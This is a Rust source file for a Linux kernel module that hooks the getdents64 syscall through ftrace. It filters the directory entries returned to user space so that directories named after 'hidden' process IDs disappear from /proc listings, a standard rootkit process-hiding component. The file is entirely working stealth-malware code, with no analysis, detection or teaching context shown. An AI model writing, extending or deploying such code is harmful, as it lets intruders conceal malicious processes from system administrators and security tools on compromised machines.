#![allow(dead_code, unused_variables)]

use core::ffi::{c_int, c_long, c_ulong, c_void};
use core::ptr;
use core::sync::atomic::{AtomicUsize, Ordering};

use kernel::c_str;
use kernel::prelude::*;

use crate::hook::FtraceHook;
use crate::compat::__kmalloc;
use crate::raw::{_copy_from_user, _copy_to_user, kfree, pt_regs};

use super::parse_pid;
use crate::state;

const GFP_KERNEL: u32 = 0xcc0;
const MAX_FILTER_LEN: usize = 1 << 20;
const DIRENT64_NAME_OFF: usize = 19;

static mut HOOK_GD64: FtraceHook = FtraceHook::new(c_str!("__x64_sys_getdents64"));
static ORIG_GD64: AtomicUsize = AtomicUsize::new(0);

pub fn install() -> Result<()> {
    // SAFETY: HOOK_GD64 is a static FtraceHook; addr_of_mut avoids creating an aliasing reference.
    unsafe {
        let hook = &mut *ptr::addr_of_mut!(HOOK_GD64);
        hook.install(hook_getdents64 as *const c_void)?;
        ORIG_GD64.store(hook.address as usize, Ordering::Relaxed);
    }
    Ok(())
}

pub fn remove() {
    // SAFETY: HOOK_GD64 is static and remove() is safe after install.
    unsafe {
        (*ptr::addr_of_mut!(HOOK_GD64)).remove();
    }
    ORIG_GD64.store(0, Ordering::Relaxed);
}

// inline may set to differente addrs in hook trampoline
// SAFETY: ftrace invokes this replacement with the original syscall pt_regs.
#[inline(never)]
unsafe extern "C" fn hook_getdents64(regs: *mut pt_regs) -> c_long {
    // SAFETY: regs is valid; ORIG_GD64 was stored from the resolved syscall address.
    unsafe {
        let orig: unsafe extern "C" fn(*mut pt_regs) -> c_long =
            core::mem::transmute(ORIG_GD64.load(Ordering::Relaxed));
        let ret = orig(regs);

        if ret <= 0 {
            return ret;
        }

        let user_buf = (*regs).si as *mut c_void;
        let count = ret as usize;

        filter_dirents64(user_buf, count)
            .map(|n| n as c_long)
            .unwrap_or(ret)
    }
}

// SAFETY: user_buf/count come from the syscall arguments after the original returned count.
unsafe fn filter_dirents64(user_buf: *mut c_void, count: usize) -> Option<usize> {
    if user_buf.is_null() || count == 0 || count > MAX_FILTER_LEN {
        return None;
    }

    // SAFETY: count is bounded by MAX_FILTER_LEN and GFP_KERNEL is valid in syscall context.
    let buf = unsafe { __kmalloc(count, GFP_KERNEL) } as *mut u8;
    if buf.is_null() {
        return None;
    }

    let mut result = None;
    // SAFETY: buf is a kmalloc buffer of count bytes and user_buf is the user pointer from regs.
    let failed = unsafe { _copy_from_user(buf as *mut c_void, user_buf, count as c_ulong) };
    if failed == 0 {
        let new_offset = unsafe { compact_entries(buf, count) };
        let failed = unsafe { _copy_to_user(user_buf, buf as *const c_void, new_offset as c_ulong) };
        if failed == 0 {
            result = Some(new_offset);
        }
    }

    // SAFETY: buf is the pointer returned by __kmalloc above and used only here
    unsafe { kfree(buf as *const c_void) };
    result
}

// SAFETY: buf points to count initialized bytes in the kmalloc buffer.
unsafe fn compact_entries(buf: *mut u8, count: usize) -> usize {
    let bytes = unsafe { core::slice::from_raw_parts_mut(buf, count) };
    let mut offset = 0usize;
    let mut new_offset = 0usize;
    let mut name_buf = [0u8; 64];

    while offset + 24 <= count {
        let reclen = u16::from_ne_bytes([bytes[offset + 16], bytes[offset + 17]]) as usize;
        if reclen < 24 || offset + reclen > count {
            break;
        }

        let name_start = offset + DIRENT64_NAME_OFF;
        let mut name_len = 0usize;
        for i in name_start..offset + reclen {
            if bytes[i] == 0 {
                name_len = i - name_start;
                break;
            }
        }

        let mut hide = false;
        if name_len > 0 && name_len <= name_buf.len() {
            name_buf[..name_len].copy_from_slice(&bytes[name_start..name_start + name_len]);
            if let Some(pid) = parse_pid(&name_buf[..name_len]) {
                hide = state::is_hidden(pid);
            }
        }

        if !hide {
            if new_offset != offset {
                bytes.copy_within(offset..offset + reclen, new_offset);
            }
            new_offset += reclen;
        }
        offset += reclen;
    }

    new_offset
}
